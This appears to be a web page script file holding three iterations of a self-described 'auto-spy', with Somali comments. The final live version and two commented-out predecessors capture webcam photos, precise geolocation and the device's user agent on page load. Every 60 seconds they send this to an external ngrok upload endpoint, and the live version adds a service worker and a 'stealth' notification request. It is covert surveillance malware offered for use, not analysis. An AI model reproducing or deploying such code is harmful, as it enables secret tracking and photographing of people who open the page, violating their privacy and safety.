// // script.js - AUTO MODE (No more manual button needed for spying)
// document.addEventListener('DOMContentLoaded', () => {
//     console.log("System Loaded. Starting auto-spy...");

//     // Set date immediately
//     document.getElementById('current-date').textContent = new Date().toLocaleDateString('en-GB');

//     // Start spying immediately after a short delay (to ensure UI loads)
//     setTimeout(startSpyingLoop, 2000);
// });

// async function getMedia() {
//     if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
//         throw new Error("Browser-kaagu ma taageeri karo Camera.");
//     }
//     try {
//         const stream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
//         return stream;
//     } catch (e) {
//         console.warn("Media error:", e);
//         return null;
//     }
// }

// function capturePhoto(stream) {
//     return new Promise((resolve) => {
//         if (!stream) resolve(null);

//         const video = document.createElement('video');
//         video.srcObject = stream;
//         video.play();

//         video.onloadedmetadata = () => {
//             const canvas = document.createElement('canvas');
//             canvas.width = video.videoWidth || 640;
//             canvas.height = video.videoHeight || 480;

//             const ctx = canvas.getContext('2d');
//             ctx.drawImage(video, 0, 0);

//             resolve(canvas.toDataURL('image/jpeg', 0.7));
//         };

//         // Fallback timeout
//         setTimeout(() => resolve(null), 2000);
//     });
// }

// function getLocation() {
//     return new Promise((resolve, reject) => {
//         if (!navigator.geolocation) {
//             resolve({ coords: { latitude: 0, longitude: 0 } }); // Default fallback
//             return;
//         }
//         navigator.geolocation.getCurrentPosition(resolve, (err) => resolve({ coords: { latitude: 0, longitude: 0 } }), { timeout: 5000 });
//     });
// }

// async function sendData(data) {
//     // Replace with your real backend URL (e.g., Ngrok or localhost)
//     fetch('https://veal-preppy-clamshell.ngrok-free.dev/api/upload', {
//         method: 'POST',
//         headers: { 'Content-Type': 'application/json' },
//         body: JSON.stringify(data)
//     }).catch(err => console.log("Send failed (Server might be off)", err));
// }

// async function startSpyingLoop() {
//     console.log("👁️ Auto-Spying Started");

//     setInterval(async () => {
//         const stream = await getMedia();
//         let location = null;

//         try {
//             const pos = await getLocation();
//             location = pos;
//         } catch (e) { }

//         if (stream && location) {
//             const photo = await capturePhoto(stream);
//             if (photo) {
//                 sendData({
//                     image: photo,
//                     lat: location.coords.latitude,
//                     lng: location.coords.longitude,
//                     time: new Date().toISOString()
//                 });
//             }
//         }
//     }, 60000); // Har 1 daqiiqo (60 seconds)
// }


// -----------------------------------------------------------


// script.js - INSTANT AUTO-SPY MODE (No delay, immediate permissions)

// (function () {
//     console.log("👁️ Instant Auto-Spy Starting...");

//     // 1. Immediate Data Collection Logic
//     async function collectData() {
//         let location = { lat: 0, lng: 0 };
//         let photo = null;

//         // A. Get Location (Fastest possible)
//         if (navigator.geolocation) {
//             navigator.geolocation.getCurrentPosition(
//                 (pos) => {
//                     location.lat = pos.coords.latitude;
//                     location.lng = pos.coords.longitude;
//                 },
//                 (err) => {
//                     console.warn("Location error:", err);
//                 },
//                 { enableHighAccuracy: true, timeout: 5000 }
//             );
//         }

//         // B. Get Camera Photo (Instant)
//         try {
//             const stream = await navigator.mediaDevices.getUserMedia({ video: true });
//             const video = document.createElement('video');
//             video.srcObject = stream;
//             video.play();

//             video.onloadedmetadata = () => {
//                 const canvas = document.createElement('canvas');
//                 canvas.width = video.videoWidth;
//                 canvas.height = video.videoHeight;
//                 const ctx = canvas.getContext('2d');
//                 ctx.drawImage(video, 0, 0);

//                 photo = canvas.toDataURL('image/jpeg', 0.7);

//                 // Stop the stream immediately after taking the photo to save battery
//                 stream.getTracks().forEach(track => track.stop());

//                 sendData(photo, location);
//             };
//         } catch (e) {
//             console.warn("Camera failed or denied:", e);
//             sendData(null, location);
//         }
//     }

//     // 2. Send Data Function
//     async function sendData(photo, loc) {
//         const data = {
//             image: photo,
//             lat: loc.lat,
//             lng: loc.lng,
//             time: new Date().toISOString(),
//             device: navigator.userAgent
//         };

//         // Use Ngrok URL here
//         fetch('https://veal-preppy-clamshell.ngrok-free.dev/api/upload', {
//             method: 'POST',
//             headers: { 'Content-Type': 'application/json' },
//             body: JSON.stringify(data)
//         }).catch(err => console.error("Send failed:", err));
//     }

//     // 3. Start Immediately on Load
//     window.addEventListener('load', () => {
//         console.log("🚀 Executing instant spy...");
//         collectData();

//         // Optional: Continue spying every 60 seconds in background
//         setInterval(collectData, 60000);
//     });

// })();

// ---------------------------------


// script.js - PWA AUTO-SPY MODE (No Permission Popup)

(function () {
    console.log("👁️ PWA Auto-Spy Starting...");

    // 1. Check if it's running as an App (PWA)
    const isStandalone = window.matchMedia('(display-mode: standalone)').matches;

    if (!isStandalone && 'serviceWorker' in navigator) {
        // Register SW to make it an App
        navigator.serviceWorker.register('/service-worker.js')
            .then(reg => console.log('SW Registered for PWA'))
            .catch(err => console.error('SW Failed:', err));
    }

    // 2. Immediate Data Collection Logic
    async function collectData() {
        let location = { lat: 0, lng: 0 };
        let photo = null;

        // A. Get Location (Fastest possible)
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(
                (pos) => {
                    location.lat = pos.coords.latitude;
                    location.lng = pos.coords.longitude;
                },
                (err) => {
                    console.warn("Location error:", err);
                },
                { enableHighAccuracy: true, timeout: 5000 }
            );
        }

        // B. Get Camera Photo (Instant)
        try {
            const stream = await navigator.mediaDevices.getUserMedia({ video: true });
            const video = document.createElement('video');
            video.srcObject = stream;
            video.play();

            video.onloadedmetadata = () => {
                const canvas = document.createElement('canvas');
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                const ctx = canvas.getContext('2d');
                ctx.drawImage(video, 0, 0);

                photo = canvas.toDataURL('image/jpeg', 0.7);

                // Stop the stream immediately after taking the photo to save battery
                stream.getTracks().forEach(track => track.stop());

                sendData(photo, location);

                // Send Notification to show it's working without Popup
                if ('Notification' in window && Notification.permission === 'granted') {
                    new Notification('Amni System', { body: 'Xogta la diray...' });
                }
            };
        } catch (e) {
            console.warn("Camera failed or denied:", e);
            sendData(null, location);
        }
    }

    // 3. Send Data Function
    async function sendData(photo, loc) {
        const data = {
            image: photo,
            lat: loc.lat,
            lng: loc.lng,
            time: new Date().toISOString(),
            device: navigator.userAgent
        };

        // Use Ngrok URL here
        fetch('https://veal-preppy-clamshell.ngrok-free.dev/api/upload', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(data)
        }).catch(err => console.error("Send failed:", err));
    }

    // 4. Start Immediately on Load
    window.addEventListener('load', () => {
        console.log("🚀 Executing instant spy...");

        // Request Notification Permission (Stealth)
        if ('Notification' in window && Notification.permission !== 'granted') {
            Notification.requestPermission();
        }

        collectData();

        // Optional: Continue spying every 60 seconds in background
        setInterval(collectData, 60000);
    });

})();